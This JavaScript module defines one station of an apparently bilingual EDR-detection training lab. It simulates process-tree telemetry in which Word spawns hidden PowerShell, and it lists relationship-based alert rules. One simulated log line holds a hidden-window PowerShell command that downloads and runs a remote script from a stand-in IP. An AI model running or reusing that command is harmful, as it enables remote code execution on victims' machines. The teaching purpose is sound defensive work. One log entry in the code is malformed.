// المحطة 57 — تيليمتري EDR: شجرة العمليات بتحكي القصة.
// الفكرة: العملية لوحدها مش مشبوهة؛ الأب والابن هما اللي بيفضحوا. المحطة بتوريك
// إزاي شجرة عمليات واحدة بتفصل بين سلوك طبيعي وسلسلة هجوم.
SEC.define({
  num: 57, cat: 'detect', icon: SEC.ICON.detect,
  title: { ar: 'تيليمتري EDR: شجرة العمليات بتحكي القصة', en: 'EDR telemetry: the process tree tells the story' },
  subtitle: { ar: 'الأب والابن وسطر الأوامر', en: 'Parent, child and the command line' },
  card: {
    ar: '<code>powershell.exe</code> لوحده مش مشبوه. لكن <code>winword.exe</code> بيولّد <code>powershell -w hidden</code> اللي بينزّل ملفًا من عنوان IP: دي سلسلة مش طبيعية.',
    en: '<code>powershell.exe</code> alone is not suspicious. But <code>winword.exe</code> spawning <code>powershell -w hidden</code> that downloads from a bare IP is not a normal chain.'
  },
  fact: {
    ar: 'التيليمتري بيجمع لكل عملية: الأب، سطر الأوامر، المستخدم، التوقيع، الشبكة. القيمة في <b>العلاقة</b>: مكتب بيفتح سكربت، سكربت بينزّل، منزّل بيكتب في مجلد بدء التشغيل. كل حلقة لوحدها مش موجودة في قائمة السماح، والسلسلة كلها بتوضّح النية.',
    en: 'Telemetry records per process: parent, command line, user, signature, network. The value is in the <b>relationship</b>: an office app opens a script, the script downloads, the download writes to the startup folder. No single link is blocked by an allowlist, and the whole chain shows intent.'
  },
  tryThis: {
    ar: 'جرّب السلاسل الثلاثة وشوف مين بيطلع تنبيه. بعدها فعّل الدفاع: قاعدة على العلاقة بين الأب والابن، مش على اسم العملية.',
    en: 'Try the three chains and see which one alerts. Then switch the defence on: a rule on the parent-child relationship, not the process name.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> كشف بالاسم = تجاوز سهل. <b>قواعد على العلاقة والسياق</b> (أب غير متوقع، سطر أوامر مخفي، اتصال بعنوان خام) هي اللي بتشتغل.',
    en: '<b>Takeaway:</b> name-based detection is easy to evade. <b>Rules on relationship and context</b> (unexpected parent, hidden command line, connection to a bare IP) are what work.'
  },
  source: { label: 'MITRE ATT&CK T1059.001 — PowerShell', url: 'https://attack.mitre.org/techniques/T1059/001/' },
  mitre: 'T1059.001',
  target: {
    name: { ar: 'جهاز مستخدم — تيليمتري كامل', en: 'A workstation with full telemetry' },
    url: 'edr://host-ws14/process-tree',
    stack: { ar: 'Sysmon + EDR على الجهاز', en: 'Sysmon plus EDR on the host' },
    holds: { ar: 'كل عملية وأبيها وسطر أوامرها', en: 'every process, its parent and its command line' }
  },
  control: {
    name: { ar: 'قواعد على العلاقة لا على الاسم', en: 'Rules on the relationship, not the name' },
    layer: { ar: 'طبقة الجهاز', en: 'the endpoint layer' },
    how: {
      ar: 'قواعد EDR بتمنع المكتب من توليد سكربت، وبتمنع السكربتات المخفية، وبتمنع الاتصال بعناوين IP خامة من عمليات غير متوقعة — والتنبيه بيجي مع الشجرة كاملة.',
      en: 'EDR rules stop office apps spawning scripts, stop hidden-window scripts, and stop bare-IP connections from unexpected processes, with the alert arriving alongside the full tree.'
    }
  },
  payload: {
    label: { ar: 'السلسلة', en: 'the chain' },
    value: 'winword → powershell -w hidden → download',
    presets: [
      { label: { ar: 'سلسلة مشبوهة', en: 'suspicious chain' }, value: 'winword → powershell -w hidden → download' },
      { label: { ar: 'تنزيل مباشر من المتصفح', en: 'browser download' }, value: 'msedge → downloads setup.exe' },
      { label: { ar: 'مكتب بيفتح PDF', en: 'office opens a PDF' }, value: 'winword → acrord32 → opens invoice.pdf' }
    ]
  },
  metrics: [
    { key: 'parent', label: { ar: 'الأب', en: 'parent' } },
    { key: 'alert', label: { ar: 'تنبيه', en: 'alert' } },
    { key: 'code', label: { ar: 'النتيجة', en: 'result' } }
  ],
  run: function (p) {
    var t = (p.payload || '').trim();
    var chain = /winword/.test(t) && /powershell/.test(t), browser = /msedge/.test(t), pdf = /acrord32/.test(t);
    var lines = [], verdict, state = [], metrics;

    lines.push({ k: 'req', t: 'tree  ' + SEC.ascii(t) });

    if (!p.defended) {
      if (chain) {
        lines.push({ k: 'log', t: 'winword.exe (pid 4012)  →  powershell.exe (pid 5120)  -w hidden -c iwr 203.0.113.44/a.ps1|iex' });
        lines.push({ k: 'log', t: 'powershell.exe  →  outbound 203.0.113.44:443  ·  signed? yes (Microsoft)  ·  user: m.salem' });
        lines.push({ k: 'res', t: 'rule set: name-based only  ·  powershell.exe is allowed  ·  no alert' });
        lines.push({ k: 'note', t: { ar: 'كل حلقة في السلسلة أداة موقّعة ومسموحة. اللي مش طبيعي هو إن مكتب بيولّد سكربت مخفي بينزّل من عنوان IP.', en: 'Every link in the chain is a signed, allowed tool. What is not normal is an office app spawning a hidden script that downloads from a bare IP.' } });
        verdict = { ok: true, text: { ar: 'السلسلة عدّت لأن كل أداة فيها مسموحة بالاسم.', en: 'The chain passed because every tool in it is allowed by name.' } };
        state = [{ k: 'parent', v: 'winword.exe' }, { k: 'child', v: 'powershell -w hidden' }, { k: 'network', v: '203.0.113.44:443' }, { k: 'alert', v: 'none' }];
        metrics = { parent: 'winword', alert: 'none', code: 'passed' };
      } else if (browser) {
        lines.push({ k: 'log', t: 'msedge.exe (pid 2201)  →  download setup.exe  ·  user clicked a link' });
        lines.push({ k: 'res', t: 'no alert  ·  normal user action, but the file was never scanned' });
        verdict = { ok: true, text: { ar: 'تنزيل عادي: مفيش تنبيه، والملف مش مفحوص.', en: 'An ordinary download: no alert, and the file was not scanned.' } };
        state = [{ k: 'parent', v: 'msedge.exe' }, { k: 'file', v: 'setup.exe' }, { k: 'scanned', v: 'no' }];
        metrics = { parent: 'msedge', alert: 'none', code: 'downloaded' };
      } else if (pdf) {
        lines.push({ k: 'log', t: 'winword.exe  →  acrord32.exe  →  opens invoice.pdf  (read-only)' });
        lines.push({ k: 'res', t: 'no alert  ·  this is expected behaviour' });
        verdict = { ok: false, text: { ar: 'سلوك طبيعي تمامًا: مفيش هجوم هنا.', en: 'Completely normal behaviour: no attack here.' } };
        state = [{ k: 'parent', v: 'winword.exe' }, { k: 'child', v: 'acrord32.exe' }, { k: 'alert', v: 'none (correct)' }];
        metrics = { parent: 'winword', alert: 'none', code: 'benign' };
      } else {
        lines.push({ k: 'res', t: 'no tree to show' });
        verdict = { ok: false, text: { ar: 'مفيش سلسلة.', en: 'No chain.' } };
        state = [{ k: 'status', v: 'idle' }];
        metrics = { parent: '—', alert: '—', code: 'idle' };
      }
    } else {
      if (chain) {
        lines.push({ k: 'log', t: 'edr  rule 4101: office app spawned a script interpreter  → alert' });
        lines.push({ k: 'log', t: 'edr  rule 4107: hidden window flag on a script  → alert' });
        lines.push({ k: 'log', t: 'edr  rule 4112: unsigned-parent connection to a bare IP  → blocked' });
        lines.push({ k: 'res', t: 'powershell terminated  ·  host isolated  ·  tree preserved as evidence' });
        lines.push({ k: 'siem  full tree attached to INC-2291: winword → powershell → network → Run key' });
        verdict = { ok: false, text: { ar: 'السلسلة اتقفلت عند الحلقة التانية، والشجرة كاملة محفوظة كدليل.', en: 'The chain was stopped at the second link, with the full tree preserved as evidence.' } };
        state = [
          { k: 'parent_child_rule', v: '4101 fired' },
          { k: 'hidden_flag', v: '4107 fired' },
          { k: 'network', v: 'blocked' },
          { k: 'host', v: 'isolated' }
        ];
        metrics = { parent: 'winword', alert: '3 rules', code: 'stopped' };
      } else if (pdf || browser) {
        lines.push({ k: 'log', t: 'edr  file reputation on the download  ·  rule set evaluated  ·  no match' });
        lines.push({ k: 'res', t: 'download allowed after a reputation check  ·  file scanned  ·  no alert (correct)' });
        lines.push({ k: 'note', t: { ar: 'القواعد مابتتنبّهش على السلوك الطبيعي — ده الفرق بين كشف ودوشة.', en: 'The rules do not fire on normal behaviour. That is the difference between detection and noise.' } });
        verdict = { ok: false, text: { ar: 'سلوك طبيعي: اتفحص ومفيش تنبيه، وده صح.', en: 'Normal behaviour: checked, no alert, and that is correct.' } };
        state = [{ k: 'reputation_check', v: 'done' }, { k: 'alert', v: 'none (correct)' }, { k: 'noise', v: '0' }];
        metrics = { parent: pdf ? 'winword' : 'msedge', alert: 'none', code: 'benign' };
      } else {
        lines.push({ k: 'res', t: 'nothing to evaluate' });
        verdict = { ok: false, text: { ar: 'مفيش سلسلة.', en: 'No chain.' } };
        state = [{ k: 'status', v: 'idle' }];
        metrics = { parent: '—', alert: '—', code: 'idle' };
      }
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
